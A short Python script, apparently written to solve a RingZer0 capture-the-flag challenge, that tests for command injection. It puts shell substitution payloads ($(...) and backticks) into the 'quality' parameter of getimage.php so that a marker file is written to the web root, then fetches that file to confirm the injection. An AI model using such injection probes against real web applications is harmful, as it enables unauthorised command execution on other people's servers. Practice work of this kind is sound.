#!/usr/bin/env python3
import secrets
from urllib.parse import quote

import requests

ROOT = "http://challenges.ringzer0ctf.com:10327"
nonce = "codex_" + secrets.token_hex(6)
filename = f"{nonce}.txt"
payloads = [
    f"75$(printf {nonce} > /var/www/html/{filename})",
    f'75`printf {nonce} > /var/www/html/{filename}.bt`',
]

for p in payloads:
    url = ROOT + "/getimage.php?id=1&quality=" + quote(p)
    r = requests.get(url, timeout=8)
    print("probe", repr(p), "len", len(r.content))

for name in [filename, filename + ".bt"]:
    r = requests.get(ROOT + "/" + name, timeout=8)
    print("fetch", name, r.status_code, r.headers.get("content-type"), len(r.content), r.text[:120])
